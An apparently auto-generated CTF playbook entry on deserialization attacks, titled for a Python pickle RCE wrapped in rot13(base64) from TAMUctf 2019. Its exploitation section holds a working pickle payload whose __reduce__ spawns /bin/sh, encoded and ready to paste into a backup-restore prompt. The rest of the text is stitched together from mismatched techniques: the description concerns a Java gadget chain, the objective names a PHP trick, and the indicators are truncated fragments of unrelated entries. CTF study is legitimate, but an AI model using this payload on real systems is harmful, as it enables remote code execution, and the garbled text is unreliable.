# CTF Web - Deserialization & Execution Attacks - Python Pickle RCE Wrapped in ROT13(Base64) (TAMUctf 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CF6F39CDF6971F38`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/server-side-deser.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/server-side-deser.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web

**Category:** `web`
**Subcategory:** `deserialization`
**Platform:** Web CTF
**Difficulty:** medium

## Description

Custom Java gadget chain that calls a static method (Flag.getFlag()) without any off-the-shelf ysoserial gadget. The chain uses TiedMapEntry wrapping a LazyMap whose factory is a ChainedTransformer(ConstantTransformer(Flag.class), InvokerTransformer("getMethod", ...), InvokerTransformer("invoke", ...)). Because LazyMap evaluates its factory on get() before serialization completes, the payload must smuggle the TiedMapEntry into a parent HashMap *after* building it — done by reflecting into HashMap.table and writing the entry directly.

## Concept

Custom Java gadget chain that calls a static method (Flag.getFlag()) without any off-the-shelf ysoserial gadget. The chain uses TiedMapEntry wrapping a LazyMap whose factory is a ChainedTransformer(ConstantTransformer(Flag.class), InvokerTransformer("getMethod", ...), InvokerTransformer("invoke", ...)). Because LazyMap evaluates its factory on get() before serialization completes, the payload must smuggle the TiedMapEntry into a parent HashMap *after* building it — done by reflecting into HashMap.table and writing the entry directly.

## Objective

Apply the documented PHP Serialization Length Manipulation via Filter Word Expansion (0CTF 2016) technique when a challenge shows the same pattern.

## Prerequisites

- ysoserial
- Java runtime
- Collaborator or DNS callback

## Validation Notes

Extracted from a public source document. Not independently executed in this environment.

## Indicators

- AC ED 00 05 magic
- rO0AB base64 blob
- application/x-java-serialized-object
- ObjectInputStream.readObject in source
- Java apps using ObjectInputStream.readObject() on untrusted input. Serialized Java objects in cookies, POST bodies, or ViewState (base64-encoded, starts with rO0AB or hex aced0005)
- Java Deserialization (ysoserial)
- Python apps deserializing untrusted data with pickle.loads(), pickle.load(), or shelve. Common in Flask/Django session cookies, cached objects, ML model files (.pkl), Redis-stored
- Python Pickle Deserialization
- Server checks a condition (balance, registration uniqueness, coupon validity) then performs an action in separate steps. Concurrent requests between check and action bypass the val
- Race Conditions (Time-of-Check to Time-of-Use)
- Chain multiple pickle operations in a single pickle.loads() call by stripping the STOP opcode (\x2e) from the first payload and concatenating a second payload.
- Pickle Chaining via STOP Opcode Stripping (VolgaCTF 2013)
- Java's XMLDecoder automatically instantiates classes and invokes methods from XML input. Craft XML to execute arbitrary commands:
- Java XMLDecoder Deserialization RCE (HackIM 2016)
- Json.NET (Newtonsoft.Json) with TypeNameHandling.All or TypeNameHandling.Objects deserializes the $type field to instantiate arbitrary classes. By injecting a $type value pointing
- NET JSON TypeNameHandling Deserialization (DefCamp 2017)
- A post-serialization string filter replaces "where" (5 chars) with "hacker" (6 chars), creating a length mismatch in the serialized string. The serialized length field says N bytes
- PHP Serialization Length Manipulation via Filter Word Expansion (0CTF 2016)
- Custom Java gadget chain that calls a static method (Flag.getFlag()) without any off-the-shelf ysoserial gadget. The chain uses TiedMapEntry wrapping a LazyMap whose factory is a C
- Java TiedMapEntry + LazyMap + Reflection HashMap Patch (Trend Micro 2018)
- werkzeug.contrib.securecookie.SecureCookie serializes session data with pickle. Once the Flask SECRET_KEY leaks (for example via SSRF reading /proc/self/environ), any cookie re-sig
- Werkzeug SecureCookie Pickle RCE after SECRET KEY Leak (CSAW 2018 Finals)
- A PHP endpoint unserializes $_GET['gg'], and the gadget's destruct() calls doit() which curls $this->url. A blacklist blocks .php/.txt/.html via strpos($this->url, $ext), but PHP d
- PHP unserialize + Double URL Encoding curl LFI (FireShell CTF 2019)
- Backup/restore endpoint round-trips Python objects through pickle, but encodes the result as rot13(base64(pickle.dumps(obj))) to obscure the format. The wrapper does not change exp
- Python Pickle RCE Wrapped in ROT13(Base64) (TAMUctf 2019)

## Tools

ysoserial, GadgetProbe, ysoserial-modified, curl, Burp Java Deserialization Scanner, burpsuite, python, file

## Phases

### analysis: Recognize Python Pickle RCE Wrapped in ROT13(Base64) (TAMUctf 2019)

Backup/restore endpoint round-trips Python objects through pickle, but encodes the result as rot13(base64(pickle.dumps(obj))) to obscure the format. The wrapper does not change exploitability — compose the inverse transforms before sending a reduce payload:

### exploitation: Python Pickle RCE Wrapped in ROT13(Base64) (TAMUctf 2019)

Apply the documented python pickle rce wrapped in rot13(base64) (tamuctf 2019) technique with challenge-specific parameters and inspect the result.

```python
import base64, codecs, pickle, subprocess

def make_backup(obj):
    s = base64.b64encode(pickle.dumps(obj)).decode()
    return codecs.encode(s, 'rot-13')

def parse_backup(blob):
    s = codecs.decode(blob, 'rot-13')
    return pickle.loads(base64.b64decode(s))

class RunBinSh:
    def __reduce__(self):
        return (subprocess.Popen, (('/bin/sh',),))

print(make_backup(RunBinSh()))
# -> tNAwp3IvpUWiL2Im... paste into the "Load your backed up list" prompt
```

## Lessons Learned

- URLDNS is the safest first detection gadget.
- Content-Type may need to be application/x-java-serialized-object.

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/server-side-deser.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/server-side-deser.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#java-deserialization-ysoserial
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#python-pickle-deserialization
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#race-conditions-time-of-check-to-time-of-use
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#pickle-chaining-via-stop-opcode-stripping-volgactf-2013
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#java-xmldecoder-deserialization-rce-hackim-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#net-json-typenamehandling-deserialization-defcamp-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#php-serialization-length-manipulation-via-filter-word-expansion-0ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#java-tiedmapentry-lazymap-reflection-hashmap-patch-trend-micro-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#werkzeug-securecookie-pickle-rce-after-secret-key-leak-csaw-2018-finals
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#php-unserialize-double-url-encoding-curl-lfi-fireshell-ctf-2019
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-web/server-side-deser.md#python-pickle-rce-wrapped-in-rot13base64-tamuctf-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
